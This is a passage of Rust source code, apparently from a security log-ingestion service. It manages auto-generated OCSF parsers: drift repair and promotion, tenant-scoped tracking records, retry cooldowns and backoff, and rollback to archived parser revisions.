                    parser_name: effective_name,
                    drift_detected: true,
                    trigger_reason: DriftTriggerReason::None,
                    telemetry: registry
                        .drift_snapshot_for_tenant(&effective_tenant, &parsed_existing.name),
                    repair_attempted: true,
                    promotion_allowed: false,
                    promoted_v2: false,
                    v1_kept_live: true,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    blocked_reason: Some(collision),
                    golden_total: repair.golden_total,
                    golden_passed: repair.golden_passed,
                    regression_errors: repair.regression_errors,
                    v1_field_retention_ratio: repair.v1_field_retention_ratio,
                    dropped_v1_fields: repair.dropped_v1_fields,
                    backend_used: Some(repair.artifact.backend_used),
                    verification: Some(repair.artifact.verification),
                    repaired_yaml: Some(repair.artifact.parser_yaml),
                    token_usage: Some(repair.artifact.token_usage),
                });
            }
        };
        if !do_global_builtin_swap {
            for extra_fp in all_fps.iter().skip(1) {
                if let Ok(new_gen) =
                    registry.bind_fingerprint_for_tenant(&effective_tenant, extra_fp, &effective_name)
                {
                    generation = new_gen;
                }
            }
        }
        let hotswap_us = t_swap.elapsed().as_micros().min(u128::from(u64::MAX)) as u64;

        let mut final_revision = next_revision;
        let persisted_path = if do_global_builtin_swap {
            // Explicit platform-global built-in swap stays outside tenant `auto_parsers/<tenant>/`.
            None
        } else if let Some(dir) = auto_parsers_dir {
            let _rev_guard = self
                .revision_lock
                .lock()
                .expect("forge revision lock poisoned");
            let (path, archived_ver) = persist_parser_atomic_with_archive(
                dir,
                &safe_tenant,
                &effective_name,
                &repair.artifact.parser_yaml,
                &mut meta,
                None,
            )?;
            final_revision = archived_ver;
            Some(path)
        } else {
            None
        };

        let allows_base = repair.artifact.ir.router.branches.iter().any(|b| b.class_uid == 0)
            || repair
                .artifact
                .ir
                .golden_samples
                .iter()
                .any(|g| g.expect_class_uid == 0);
        if allows_base {
            let scope = (!do_global_builtin_swap).then_some(effective_tenant.as_str());
            registry.set_parser_allows_base_event_for_tenant(scope, &effective_name, true);
        }
        self.clear_drift_blocked(&effective_tenant, &effective_name, auto_parsers_dir);

        let record = AutoForgedParserRecord {
            parser_name: effective_name.clone(),
            source_type: repair.artifact.source_type.clone(),
            ocsf_version: repair.artifact.ocsf_version.clone(),
            tenant_id: effective_tenant,
            fingerprints: all_fps,
            backend_used: repair.artifact.backend_used.clone(),
            revision: final_revision,
            updated_at_ms: now_ms,
            parser_yaml: repair.artifact.parser_yaml.clone(),
            yaml_sha256: crate::ingest::enrich::sha256_hex(repair.artifact.parser_yaml.as_bytes()),
            ir: Some(repair.artifact.ir.clone()),
            persisted_path: persisted_path.clone(),
            disabled: false,
            last_drift_blocked_reason: None,
            last_drift_blocked_at_ms: None,
            last_drift_regression_errors: Vec::new(),
        };
        let promote_cache_entry = (!do_global_builtin_swap)
            .then(|| build_promote_cache_from_yaml(&repair.artifact.parser_yaml, &effective_name, &[]))
            .flatten();
        self.tracked
            .write()
            .expect("forge tracked lock poisoned")
            .insert(tracked_key.clone(), record);
        self.set_promote_cache(tracked_key, promote_cache_entry);

        Ok(DriftCheckOutcome {
            parser_name: effective_name,
            drift_detected: true,
            trigger_reason: DriftTriggerReason::None,
            telemetry: None,
            repair_attempted: true,
            promotion_allowed: true,
            promoted_v2: true,
            v1_kept_live: false,
            generation: Some(generation),
            hotswap_us,
            persisted_path: persisted_path.map(|p| p.display().to_string()),
            blocked_reason: None,
            golden_total: repair.golden_total,
            golden_passed: repair.golden_passed,
            regression_errors: repair.regression_errors,
            v1_field_retention_ratio: repair.v1_field_retention_ratio,
            dropped_v1_fields: repair.dropped_v1_fields,
            backend_used: Some(repair.artifact.backend_used),
            verification: Some(repair.artifact.verification),
            repaired_yaml: Some(repair.artifact.parser_yaml),
            token_usage: Some(repair.artifact.token_usage),
        })
    }

    /// Register an existing `parser.yaml` in the tracked auto-parser table (keyed by
    /// `(tenant_id, parser_name_lc)`).
    pub fn register_tracked_parser(&self, mut record: AutoForgedParserRecord) {
        if record.yaml_sha256.is_empty() && !record.parser_yaml.is_empty() {
            record.yaml_sha256 = crate::ingest::enrich::sha256_hex(record.parser_yaml.as_bytes());
        }
        let key = (
            normalize_tenant_id(&record.tenant_id),
            record.parser_name.to_ascii_lowercase(),
        );
        self.tracked
            .write()
            .expect("forge tracked lock poisoned")
            .insert(key.clone(), record);
        self.set_promote_cache(key, None);
    }

    fn set_promote_cache(&self, key: (String, String), entry: Option<TrackedPromoteCache>) {
        let mut cache = self
            .promote_cache
            .write()
            .expect("forge promote cache lock poisoned");
        match entry {
            Some(v) => {
                cache.insert(key, v);
            }
            None => {
                cache.remove(&key);
            }
        }
    }

    /// Fast-path check for revisioned `POST /internal/parsers/forge/promote`: returns `Some` iff
    /// the exact `(tenant_id, parser_name)` is already tracked with the exact same `parser_yaml`
    /// (`yaml_sha256`), `disabled` state, live `ParserRegistry` presence, resolved `source_type`,
    /// effective fingerprint set, and samples — allowing the handler to return `200 OK`
    /// (`promoted: true, unchanged: true`) with ZERO VRL compilation and ZERO disk writes.
    #[allow(clippy::too_many_arguments)]
    pub(crate) fn try_unchanged_promote(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: Option<&Path>,
        tenant_id: Option<&str>,
        parser_name: &str,
        parser_yaml: &str,
        fingerprint: Option<&str>,
        extra_fingerprints: &[String],
        source_hint: Option<&str>,
        samples: &[String],
        install_disabled: bool,
    ) -> Option<UnchangedPromoteMatch> {
        let effective_tenant = tenant_id
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(normalize_tenant_id)
            .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string());
        let canonical_name = sanitize_parser_name(parser_name).ok()?;
        let key = (
            effective_tenant.clone(),
            canonical_name.to_ascii_lowercase(),
        );
        let record = self
            .tracked
            .read()
            .expect("forge tracked lock poisoned")
            .get(&key)
            .cloned()?;
        let cache = self
            .promote_cache
            .read()
            .expect("forge promote cache lock poisoned")
            .get(&key)
            .cloned()?;

        if record.parser_yaml.is_empty() || record.parser_yaml != parser_yaml {
            return None;
        }
        let req_yaml_sha256 = crate::ingest::enrich::sha256_hex(parser_yaml.as_bytes());
        if req_yaml_sha256 != cache.yaml_sha256 {
            return None;
        }

        if record.disabled != install_disabled {
            return None;
        }
        let loaded_active =
            registry.has_active_tenant_auto_parser(&effective_tenant, &record.parser_name);
        if install_disabled {
            if loaded_active {
                return None;
            }
            if auto_parsers_dir.is_some() {
                let persisted = record.persisted_path.as_ref()?;
                if !persisted.is_file()
                    || !persisted
                        .parent()
                        .is_some_and(|dir| dir.join(DISABLED_MARKER_FILENAME).is_file())
                {
                    return None;
                }
            }
        } else {
            if !loaded_active
                || registry.is_auto_parser_disabled(&effective_tenant, &record.parser_name)
            {
                return None;
            }
            if auto_parsers_dir.is_some() {
                let persisted = record.persisted_path.as_ref()?;
                if !persisted.is_file()
                    || persisted
                        .parent()
                        .is_some_and(|dir| dir.join(DISABLED_MARKER_FILENAME).exists())
                {
                    return None;
                }
            }
        }

        let expected_source_type = source_hint
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or(&cache.yaml_default_source_type);
        if expected_source_type != record.source_type {
            return None;
        }

        let req_samples_sha = samples_sha256(samples);
        if req_samples_sha.is_some() && req_samples_sha != cache.last_samples_sha256 {
            return None;
        }

        let mut expected_fps: BTreeSet<String> = BTreeSet::new();
        if let Some(fp) = fingerprint.map(str::trim).filter(|s| !s.is_empty()) {
            expected_fps.insert(fp.to_string());
        }
        for fp in extra_fingerprints {
            let trimmed = fp.trim();
            if !trimmed.is_empty() {
                expected_fps.insert(trimmed.to_string());
            }
        }
        // Mirror `promote_parser_yaml_with_options` (P1-09): always union all embedded golden
        // sample structural fingerprints so idempotent re-promotes match the persisted binding set.
        for fp in &cache.yaml_embedded_fingerprints {
            expected_fps.insert(fp.clone());
        }
        if expected_fps.is_empty() {
            if let Some(first_sample) = samples.iter().map(|s| s.trim()).find(|s| !s.is_empty()) {
                expected_fps.insert(structural_fingerprint(first_sample));
            }
        }
        let expected_fps: BTreeSet<String> = expected_fps.into_iter().take(64).collect();
        let existing_fps: BTreeSet<String> = record
            .fingerprints
            .iter()
            .map(|s| s.trim())
            .filter(|s| !s.is_empty())
            .map(ToOwned::to_owned)
            .collect();
        if expected_fps != existing_fps {
            return None;
        }

        let primary_fp = record
            .fingerprints
            .first()
            .cloned()
            .unwrap_or_else(|| "auto:unknown".to_string());
        Some(UnchangedPromoteMatch {
            parser_name: record.parser_name,
            source_type: record.source_type,
            ocsf_version: record.ocsf_version,
            tenant_id: record.tenant_id,
            fingerprint: primary_fp,
            backend_used: record.backend_used,
            generation: registry.generation(),
            persisted_path: record.persisted_path.map(|p| p.display().to_string()),
            yaml_sha256: cache.yaml_sha256,
            installed_disabled: install_disabled,
        })
    }

    /// List status summaries of all tracked auto-forged parsers sorted by `(tenant_id, parser_name)`.
    pub fn list_tracked_parsers(&self) -> Vec<AutoForgedParserStatus> {
        self.tracked
            .read()
            .expect("forge tracked lock poisoned")
            .values()
            .map(AutoForgedParserStatus::from)
            .collect()
    }

    /// List status summaries of tracked auto-forged parsers belonging strictly to `tenant_id`.
    pub fn list_tracked_parsers_for_tenant(&self, tenant_id: &str) -> Vec<AutoForgedParserStatus> {
        let tid = normalize_tenant_id(tenant_id);
        self.tracked
            .read()
            .expect("forge tracked lock poisoned")
            .iter()
            .filter(|((t, _), _)| t == &tid)
            .map(|(_, r)| AutoForgedParserStatus::from(r))
            .collect()
    }

    /// Look up the tracked `parser.yaml`, tenant, and fingerprints strictly for `(tenant_id, parser_name)`.
    pub fn get_tracked_record_for_tenant(
        &self,
        tenant_id: &str,
        parser_name: &str,
    ) -> Option<AutoForgedParserRecord> {
        let tid = normalize_tenant_id(tenant_id);
        self.tracked
            .read()
            .expect("forge tracked lock poisoned")
            .get(&(tid, parser_name.to_ascii_lowercase()))
            .cloned()
    }

    /// Look up the tracked record for `parser_name` (checks `DEFAULT_TENANT_ID` first, then falls
    /// back when unambiguous across tenants). Prefer [`Self::get_tracked_record_for_tenant`].
    pub fn get_tracked_record(&self, parser_name: &str) -> Option<AutoForgedParserRecord> {
        let name_lc = parser_name.to_ascii_lowercase();
        let map = self.tracked.read().expect("forge tracked lock poisoned");
        if let Some(rec) = map.get(&(DEFAULT_TENANT_ID.to_string(), name_lc.clone())) {
            return Some(rec.clone());
        }
        let mut matches = map.iter().filter(|((_, n), _)| n == &name_lc).map(|(_, r)| r);
        let first = matches.next()?;
        if matches.next().is_none() {
            Some(first.clone())
        } else {
            None
        }
    }

    pub fn blocked_repair_cooldown_remaining_secs(
        &self,
        tenant_id: &str,
        parser_name: &str,
    ) -> Option<u64> {
        let cooldown_secs = self.drift_policy.blocked_repair_cooldown_secs;
        if cooldown_secs == 0 {
            return None;
        }
        let key = (
            normalize_tenant_id(tenant_id),
            parser_name.trim().to_ascii_lowercase(),
        );
        let now_ms = chrono::Utc::now().timestamp_millis();
        if let Some(entry) = self
            .drift_blocked
            .read()
            .expect("forge drift_blocked lock poisoned")
            .get(&key)
        {
            if now_ms < entry.next_retry_after_ms {
                let remaining_ms = (entry.next_retry_after_ms - now_ms).max(1);
                return Some(((remaining_ms + 999) / 1_000) as u64);
            }
            return None;
        }
        let rec = self.get_tracked_record_for_tenant(tenant_id, parser_name)?;
        let blocked_at_ms = rec.last_drift_blocked_at_ms?;
        let elapsed_ms = now_ms.saturating_sub(blocked_at_ms);
        let cooldown_ms = (cooldown_secs as i64).saturating_mul(1_000);
        if elapsed_ms < cooldown_ms {
            let remaining_ms = (cooldown_ms - elapsed_ms).max(1);
            Some(((remaining_ms + 999) / 1_000) as u64)
        } else {
            None
        }
    }

    /// Inspect the recorded blocked-repair backoff state for `(tenant_id, parser_name)` (works for
    /// both built-in parsers and tracked auto-forged parsers).
    pub fn get_drift_blocked_state(
        &self,
        tenant_id: &str,
        parser_name: &str,
    ) -> Option<DriftBlockedState> {
        let key = (
            normalize_tenant_id(tenant_id),
            parser_name.trim().to_ascii_lowercase(),
        );
        self.drift_blocked
            .read()
            .expect("forge drift_blocked lock poisoned")
            .get(&key)
            .cloned()
    }

    fn promotion_cooldown_remaining_secs(
        &self,
        tenant_id: &str,
        parser_name: &str,
    ) -> Option<u64> {
        let cooldown_secs = self.drift_policy.min_promote_interval_secs;
        if cooldown_secs == 0 {
            return None;
        }
        let rec = self.get_tracked_record_for_tenant(tenant_id, parser_name)?;
        if rec.updated_at_ms <= 0 {
            return None;
        }
        let now_ms = chrono::Utc::now().timestamp_millis();
        let elapsed_ms = now_ms.saturating_sub(rec.updated_at_ms);
        let cooldown_ms = (cooldown_secs as i64).saturating_mul(1_000);
        if elapsed_ms < cooldown_ms {
            let remaining_ms = (cooldown_ms - elapsed_ms).max(1);
            Some(((remaining_ms + 999) / 1_000) as u64)
        } else {
            None
        }
    }

    /// Resolve the existing `parser.yaml` source (plus optional persisted `prior_ir`) for either
    /// a tracked/persisted auto-forged parser OR a built-in parser inside `self.builtin_parsers_dir`
    /// (defaulting to [`DEFAULT_PARSERS_DIR`]).
    pub fn resolve_existing_parser_source(
        &self,
        tenant_id_hint: Option<&str>,
        parser_name: &str,
        auto_parsers_dir: Option<&Path>,
    ) -> Result<ResolvedParserSource> {
        if let Some(tid) = tenant_id_hint.map(str::trim).filter(|s| !s.is_empty()) {
            if let Some(rec) = self.get_tracked_record_for_tenant(tid, parser_name) {
                return Ok(ResolvedParserSource {
                    parser_yaml: rec.parser_yaml,
                    tenant_id: rec.tenant_id,
                    fingerprints: rec.fingerprints,
                    prior_ir: rec.ir,
                    is_builtin: false,
                });
            }
        } else if let Some(rec) = self.get_tracked_record(parser_name) {
            return Ok(ResolvedParserSource {
                parser_yaml: rec.parser_yaml,
                tenant_id: rec.tenant_id,
                fingerprints: rec.fingerprints,
                prior_ir: rec.ir,
                is_builtin: false,
            });
        }
        if let Some(dir) = auto_parsers_dir {
            let safe = sanitize_parser_name(parser_name)?;
            let mut candidate_dirs = Vec::new();
            if let Some(tid) = tenant_id_hint.map(str::trim).filter(|s| !s.is_empty()) {
                let norm = normalize_tenant_id(tid);
                if let Ok(st) = sanitize_tenant_dir(&norm) {
                    for (_, tdir) in
                        collect_matching_tenant_subdirs_best_effort(dir, &norm, &st, Some(tid))
                    {
                        candidate_dirs.push(tdir.join(&safe));
                    }
                }
                if norm == DEFAULT_TENANT_ID {
                    candidate_dirs.push(dir.join(&safe));
                }
            } else {
                candidate_dirs.push(dir.join(DEFAULT_TENANT_ID).join(&safe));
                candidate_dirs.push(dir.join(&safe));
            }

            for parser_dir in candidate_dirs {
                let yaml_path = parser_dir.join(PARSER_YAML_FILENAME);
                if yaml_path.is_file() {
                    let yaml_text = fs::read_to_string(&yaml_path)
                        .with_context(|| format!("failed to read {}", yaml_path.display()))?;
                    let meta: Option<ForgePersistedMeta> =
                        fs::read_to_string(parser_dir.join(FORGE_META_FILENAME))
                            .ok()
                            .and_then(|s| serde_json::from_str(&s).ok());
                    let tenant = meta
                        .as_ref()
                        .map(|m| normalize_tenant_id(&m.tenant_id))
                        .or_else(|| tenant_id_hint.map(normalize_tenant_id))
                        .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string());
                    let prior_ir = meta.as_ref().and_then(|m| m.ir.clone());
                    let fps = meta.map(|m| m.fingerprints).unwrap_or_default();
                    return Ok(ResolvedParserSource {
                        parser_yaml: yaml_text,
                        tenant_id: tenant,
                        fingerprints: fps,
                        prior_ir,
                        is_builtin: false,
                    });
                }
            }
        }

        // Also search built-in `parsers_dir` (`resolve_default_parsers_dir()` or configured override)
        // so built-in parsers can be repaired automatically on schema drift!
        if let Some(builtin_yaml) = self.resolve_builtin_parser_yaml(parser_name) {
            return Ok(ResolvedParserSource {
                parser_yaml: builtin_yaml,
                tenant_id: tenant_id_hint
                    .map(normalize_tenant_id)
                    .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string()),
                fingerprints: Vec::new(),
                prior_ir: None,
                is_builtin: true,
            });
        }

        bail!(
            "no persisted, tracked, or built-in parser.yaml found for parser `{parser_name}` (searched builtin dir: {})",
            self.builtin_parsers_dir.display()
        )
    }

    /// Look up a built-in parser's YAML source inside `self.builtin_parsers_dir` by directory
    /// stem, stripped `_ocsf` stem, or YAML `name` / `match_values` scan.
    pub fn resolve_builtin_parser_yaml(&self, parser_name: &str) -> Option<String> {
        let dir = &self.builtin_parsers_dir;
        if !dir.is_dir() {
            return None;
        }
        let target_lc = parser_name.trim().to_ascii_lowercase();
        let safe = sanitize_parser_name(parser_name).ok()?;
        let stripped = safe.strip_suffix("_ocsf").unwrap_or(&safe);

        let mut direct_candidates = vec![dir.join(&safe).join(PARSER_YAML_FILENAME)];
        if stripped != safe {
            direct_candidates.push(dir.join(stripped).join(PARSER_YAML_FILENAME));
        }
        for path in direct_candidates {
            if path.is_file() {
                if let Ok(yaml_text) = fs::read_to_string(&path) {
                    return Some(yaml_text);
                }
            }
        }

        // Fallback scan over `<builtin_parsers_dir>/*/parser.yaml` matching `name` or `match_values`.
        let entries = fs::read_dir(dir).ok()?;
        for entry in entries.flatten() {
            let sub = entry.path();
            if !sub.is_dir() {
                continue;
            }
            let yaml_path = sub.join(PARSER_YAML_FILENAME);
            if !yaml_path.is_file() {
                continue;
            }
            let Ok(yaml_text) = fs::read_to_string(&yaml_path) else {
                continue;
            };
            if let Ok(meta) = serde_yaml::from_str::<ParserYaml>(&yaml_text) {
                if meta.name.eq_ignore_ascii_case(&target_lc)
                    || meta
                        .match_values
                        .iter()
                        .any(|mv| mv.eq_ignore_ascii_case(&target_lc))
                {
                    return Some(yaml_text);
                }
            }
        }
        None
    }

    fn record_drift_blocked(
        &self,
        tenant_id: &str,
        parser_name: &str,
        reason: String,
        regression_errors: Vec<String>,
    ) {
        self.record_drift_blocked_with_dir(tenant_id, parser_name, reason, regression_errors, None);
    }

    pub(crate) fn record_drift_blocked_with_dir(
        &self,
        tenant_id: &str,
        parser_name: &str,
        reason: String,
        regression_errors: Vec<String>,
        auto_parsers_dir: Option<&Path>,
    ) {
        let key = (
            normalize_tenant_id(tenant_id),
            parser_name.trim().to_ascii_lowercase(),
        );
        let now_ms = chrono::Utc::now().timestamp_millis();
        let base_secs = self.drift_policy.blocked_repair_cooldown_secs;

        let snapshot_to_persist = {
            let mut blocked = self
                .drift_blocked
                .write()
                .expect("forge drift_blocked lock poisoned");
            if blocked.len() >= MAX_DRIFT_BLOCKED_ENTRIES && !blocked.contains_key(&key) {
                if let Some(oldest_key) = blocked
                    .iter()
                    .min_by_key(|(_, v)| v.last_blocked_at_ms)
                    .map(|(k, _)| k.clone())
                {
                    blocked.remove(&oldest_key);
                }
            }
            let next_failures = blocked
                .get(&key)
                .map(|prev| prev.consecutive_failures.saturating_add(1))
                .unwrap_or(1);
            let backoff_secs = if base_secs == 0 {
                0
            } else {
                let shift = next_failures.saturating_sub(1).min(5);
                base_secs
                    .saturating_mul(1u64 << shift)
                    .min(MAX_DRIFT_BLOCKED_BACKOFF_SECS)
            };
            let next_retry_after_ms = now_ms.saturating_add((backoff_secs as i64).saturating_mul(1_000));
            blocked.insert(
                key.clone(),
                DriftBlockedState {
                    consecutive_failures: next_failures,
                    last_blocked_at_ms: now_ms,
                    next_retry_after_ms,
                    reason: reason.clone(),
                    regression_errors: regression_errors.clone(),
                },
            );
            auto_parsers_dir.map(|_| blocked.clone())
        };

        if let (Some(dir), Some(snap)) = (auto_parsers_dir, snapshot_to_persist) {
            persist_drift_blocked_atomic(dir, &snap);
        }

        let mut map = self.tracked.write().expect("forge tracked lock poisoned");
        if let Some(rec) = map.get_mut(&key) {
            rec.last_drift_blocked_reason = Some(reason);
            rec.last_drift_blocked_at_ms = Some(now_ms);
            rec.last_drift_regression_errors = regression_errors;
        }
    }

    fn clear_drift_blocked(
        &self,
        tenant_id: &str,
        parser_name: &str,
        auto_parsers_dir: Option<&Path>,
    ) {
        let key = (
            normalize_tenant_id(tenant_id),
            parser_name.trim().to_ascii_lowercase(),
        );
        let removed_snap = {
            let mut blocked = self
                .drift_blocked
                .write()
                .expect("forge drift_blocked lock poisoned");
            if blocked.remove(&key).is_some() {
                auto_parsers_dir.map(|_| blocked.clone())
            } else {
                None
            }
        };
        if let (Some(dir), Some(snap)) = (auto_parsers_dir, removed_snap) {
            persist_drift_blocked_atomic(dir, &snap);
        }
    }

    fn load_persisted_drift_blocked(&self, auto_parsers_dir: &Path) {
        let path = auto_parsers_dir.join(DRIFT_BLOCKED_FILENAME);
        let raw = match fs::read_to_string(&path) {
            Ok(s) => s,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return,
            Err(err) => {
                tracing::warn!(
                    path = %path.display(),
                    error = %err,
                    "failed reading persisted drift-blocked cooldown file; starting empty"
                );
                return;
            }
        };
        let rows: Vec<((String, String), DriftBlockedState)> = match serde_json::from_str(&raw) {
            Ok(v) => v,
            Err(err) => {
                tracing::warn!(
                    path = %path.display(),
                    error = %err,
                    "ignoring corrupt persisted drift-blocked cooldown file"
                );
                return;
            }
        };
        let now_ms = chrono::Utc::now().timestamp_millis();
        let mut blocked = self
            .drift_blocked
            .write()
            .expect("forge drift_blocked lock poisoned");
        for ((t, p), st) in rows.into_iter().take(MAX_DRIFT_BLOCKED_ENTRIES) {
            // Retain active or recently-blocked entries (within 24h) across restarts.
            if st.next_retry_after_ms > now_ms
                || now_ms.saturating_sub(st.last_blocked_at_ms) < 86_400_000
            {
                blocked.insert((normalize_tenant_id(&t), p.trim().to_ascii_lowercase()), st);
            }
        }
    }

    /// List all immutable archived revisions (`v1`, `v2`, ...) persisted under
    /// `<auto_parsers_dir>/.revisions/<sanitized_tenant>/<sanitized_name>/`, sorted ascending
    /// by version number.
    pub fn list_parser_revisions(
        &self,
        auto_parsers_dir: &Path,
        tenant_id: &str,
        parser_name: &str,
    ) -> Result<Vec<ParserRevisionEntry>> {
        list_parser_revisions(auto_parsers_dir, tenant_id, parser_name)
    }

    /// Roll back `(tenant_id, parser_name)` to an immutable archived revision `v<target_version>`
    /// from `<auto_parsers_dir>/.revisions/<sanitized_tenant>/<sanitized_name>/v<N>.yaml`.
    ///
    /// Re-compiles under the safe VRL 0.38 allowlist, atomically `ArcSwap` hot-swaps into
    /// `registry` (`< 1 ms`, strictly tenant-scoped), persists the restored YAML as active, and
    /// appends a new immutable revision entry recording `rollback_from_version: Some(target_version)`
    /// so no historical archive file is ever mutated or deleted.
    pub fn rollback_parser(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: &Path,
        tenant_id: &str,
        parser_name: &str,
        target_version: u64,
    ) -> Result<ParserRollbackResult> {
        if target_version == 0 {
            bail!("target_version must be >= 1");
        }
        let effective_tenant = normalize_tenant_id(tenant_id);
        let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
        let safe_name = sanitize_parser_name(parser_name)?;

        let rev_root = auto_parsers_dir.join(REVISIONS_SUBDIR);
        let canonical_rev_dir = rev_root.join(&safe_tenant).join(&safe_name);
        let rev_filename = format!("v{target_version}.yaml");
        let rev_dir = collect_matching_tenant_subdirs_best_effort(
            &rev_root,
            &effective_tenant,
            &safe_tenant,
            Some(tenant_id),
        )
        .into_iter()
        .map(|(_, tdir)| tdir.join(&safe_name))
        .find(|cand| cand.join(&rev_filename).is_file())
        .unwrap_or(canonical_rev_dir);
        let rev_yaml_path = rev_dir.join(&rev_filename);
        if !rev_yaml_path.is_file() {
            bail!(
                "revision v{target_version} not found for tenant `{effective_tenant}` parser `{safe_name}` at {}",
                rev_yaml_path.display()
            );
        }
        let target_yaml = fs::read_to_string(&rev_yaml_path)
            .with_context(|| format!("failed to read archived revision {}", rev_yaml_path.display()))?;
        let rev_meta_path = rev_dir.join(format!("v{target_version}.meta.json"));
        let rev_meta: Option<ParserRevisionMeta> = if rev_meta_path.is_file() {
            fs::read_to_string(&rev_meta_path)
                .ok()
                .and_then(|s| serde_json::from_str(&s).ok())
        } else {
            None
        };

        let parsed = parse_parser_yaml(&target_yaml)?;
        let parsed_yaml_meta: ParserYaml =
            serde_yaml::from_str(&target_yaml).context("invalid archived parser.yaml metadata")?;
        let compiled = compile_vrl_safe(&parsed.parser_vrl)
            .map_err(|e| anyhow!("safe VRL 0.38 compile failed during rollback: {e}"))?;

        let existing_tracked = self.get_tracked_record_for_tenant(&effective_tenant, &safe_name);
        let active_meta: Option<ForgePersistedMeta> = collect_matching_tenant_subdirs_best_effort(
            auto_parsers_dir,
            &effective_tenant,
            &safe_tenant,
            Some(tenant_id),
        )
        .into_iter()
        .find_map(|(_, tdir)| {
            let p = tdir.join(&safe_name).join(FORGE_META_FILENAME);
            fs::read_to_string(&p)
                .ok()
                .and_then(|s| serde_json::from_str(&s).ok())
        });

        let source_type = rev_meta
            .as_ref()
            .map(|m| m.source_type.clone())
            .or_else(|| parsed.source_type.clone())
            .or_else(|| parsed_yaml_meta.match_values.first().cloned())
            .unwrap_or_else(|| {
                safe_name
                    .strip_suffix("_ocsf")
                    .unwrap_or(&safe_name)
                    .to_string()
            });
        let ocsf_version = rev_meta
            .as_ref()
            .map(|m| m.ocsf_version.clone())
            .or_else(|| parsed.ocsf_version.clone())
            .filter(|v| !v.trim().is_empty())
            .unwrap_or_else(|| parsed_yaml_meta.ocsf_version.clone());

        let mut fingerprints = rev_meta
            .as_ref()
            .map(|m| m.fingerprints.clone())
            .filter(|v| !v.is_empty())
            .or_else(|| {
                active_meta
                    .as_ref()
                    .map(|m| m.fingerprints.clone())
                    .filter(|v| !v.is_empty())
            })
            .or_else(|| {
                existing_tracked
                    .as_ref()
                    .map(|r| r.fingerprints.clone())
                    .filter(|v| !v.is_empty())
            })
            .unwrap_or_default();
        if fingerprints.is_empty() {
            if let Some(first_sample) = parsed.golden_samples.first() {
                fingerprints.push(structural_fingerprint(&first_sample.raw));
            }
        }

        let is_builtin_override = rev_meta
            .as_ref()
            .map(|m| m.is_builtin_override)
            .or_else(|| active_meta.as_ref().map(|m| m.is_builtin_override))
            .unwrap_or(false);

        let mut match_values = parsed_yaml_meta.match_values.clone();
        if !match_values.iter().any(|m| m == &source_type) {
            match_values.push(source_type.clone());
        }
        if let Some(stripped) = safe_name.strip_suffix("_ocsf") {
            if !match_values.iter().any(|m| m == stripped) {
                match_values.push(stripped.to_string());
            }
        }
        if is_builtin_override {
            if let Some(builtin_info) = registry
                .get_global_parser_info(&safe_name)
                .filter(|info| !info.auto_forged && info.tenant_scope.is_none())
            {
                for alias in &builtin_info.match_values {
                    if !match_values.iter().any(|m| m.eq_ignore_ascii_case(alias)) {
                        match_values.push(alias.clone());
                    }
                }
            }
        }

        let baseline_keys: HashSet<String> = rev_meta
            .as_ref()
            .filter(|m| !m.baseline_unmapped_keys.is_empty())
            .map(|m| m.baseline_unmapped_keys.iter().cloned().collect())
            .unwrap_or_else(|| {
                let sample_raws: Vec<String> =
                    parsed.golden_samples.iter().map(|g| g.raw.clone()).collect();
                collect_baseline_unmapped_keys(&compiled, &sample_raws)
            });
        let mut baseline_sorted: Vec<String> = baseline_keys.iter().cloned().collect();
        baseline_sorted.sort();

        let now_ms = chrono::Utc::now().timestamp_millis();
        let backend_used = rev_meta
            .as_ref()
            .map(|m| m.backend_used.clone())
            .unwrap_or_else(|| format!("rollback:v{target_version}"));
        let ir = rev_meta.and_then(|m| m.ir).or(parsed.ir);

        let mut meta = ForgePersistedMeta {
            parser_name: safe_name.clone(),
            source_type: source_type.clone(),
            ocsf_version: ocsf_version.clone(),
            tenant_id: effective_tenant.clone(),
            fingerprints: fingerprints.clone(),
            backend_used: backend_used.clone(),
            revision: 0,
            updated_at_ms: now_ms,
            baseline_unmapped_keys: baseline_sorted,
            ir: ir.clone(),
            is_builtin_override,
            disabled: false,
        };

        let primary_fp = fingerprints.first().map(String::as_str);
        let t_swap = Instant::now();
        let lowered_program = compile_vrl_program_with_safe_fallback(&parsed.parser_vrl, compiled);
        let generation = lowered_program.and_then(|program| registry.try_hot_swap_compiled_vrl_program_with_metadata(
                &safe_name,
                program,
                parsed.parser_vrl.len(),
                Some(parsed.parser_vrl.as_bytes()),
                &ocsf_version,
                &match_values,
                primary_fp,
                HotSwapParserMetadata {
                    tenant_scope: Some(effective_tenant.clone()),
                    category: parsed_yaml_meta
                        .category
                        .or_else(|| Some("auto_forged".to_string())),
                    vendor: parsed_yaml_meta.vendor,
                    product: parsed_yaml_meta.product,
                    auto_forged: true,
                    is_pipeline: false,
                    baseline_unmapped_keys: Some(baseline_keys),
                    baseline_warmup_events: None,
                    allow_tenant_builtin_override: is_builtin_override,
                    ocsf_auto_normalize: parsed_yaml_meta.ocsf_auto_normalize,
                },
            ))
            .map_err(|e| anyhow!("rollback hot-swap refused: {e}"))?;
        for extra_fp in fingerprints.iter().skip(1) {
            let _ = registry.bind_fingerprint_for_tenant(&effective_tenant, extra_fp, &safe_name);
        }
        let hotswap_us = t_swap.elapsed().as_micros().min(u128::from(u64::MAX)) as u64;

        let (persisted_path, new_revision) = {
            let _rev_guard = self
                .revision_lock
                .lock()
                .expect("forge revision lock poisoned");
            persist_parser_atomic_with_archive(
                auto_parsers_dir,
                &safe_tenant,
                &safe_name,
                &target_yaml,
                &mut meta,
                Some(target_version),
            )?
        };

        let tracked_key = (effective_tenant.clone(), safe_name.to_ascii_lowercase());
        let record = AutoForgedParserRecord {
            parser_name: safe_name.clone(),
            source_type,
            ocsf_version,
            tenant_id: effective_tenant.clone(),
            fingerprints,
            backend_used,
            revision: new_revision,
            updated_at_ms: now_ms,
            yaml_sha256: crate::ingest::enrich::sha256_hex(target_yaml.as_bytes()),
            parser_yaml: target_yaml,
            ir,
            persisted_path: Some(persisted_path.clone()),
            disabled: false,
            last_drift_blocked_reason: None,
            last_drift_blocked_at_ms: None,
            last_drift_regression_errors: Vec::new(),
        };
